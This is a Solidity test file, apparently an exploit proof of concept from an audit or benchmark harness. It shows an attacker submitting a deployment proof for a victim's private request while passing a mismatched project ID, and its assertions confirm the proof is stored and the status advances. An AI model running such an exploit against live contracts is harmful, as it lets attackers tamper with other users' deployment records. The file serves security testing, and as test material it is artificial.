// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_23_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 projectIdA = keccak256("projectA");
        bytes32 projectIdB = keccak256("projectB");
        address victim = address(0xBEEF);
        address other = address(0xCAFE);

        // Victim creates a private deployment request with attacker as worker.
        vm.prank(victim);
        bytes32 requestID_A = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectIdA, "proposalA", attacker, "urlA"
        );

        // Unrelated project B exists.
        vm.prank(other);
        blueprint.createProjectIDAndDeploymentRequest(projectIdB, "proposalB", "urlB");

        // Attacker submits proof for requestID_A using projectId_B.
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectIdB, requestID_A, "proof");

        // Harmful outcome: proof stored and status changed despite mismatched projectId.
        (BlueprintCore.Status status, ) = blueprint.requestDeploymentStatus(requestID_A);
        assertEq(uint256(status), uint256(BlueprintCore.Status.GeneratedProof), "status not GeneratedProof");
        assertEq(blueprint.getDeploymentProof(requestID_A), "proof", "proof not stored");
    }
}
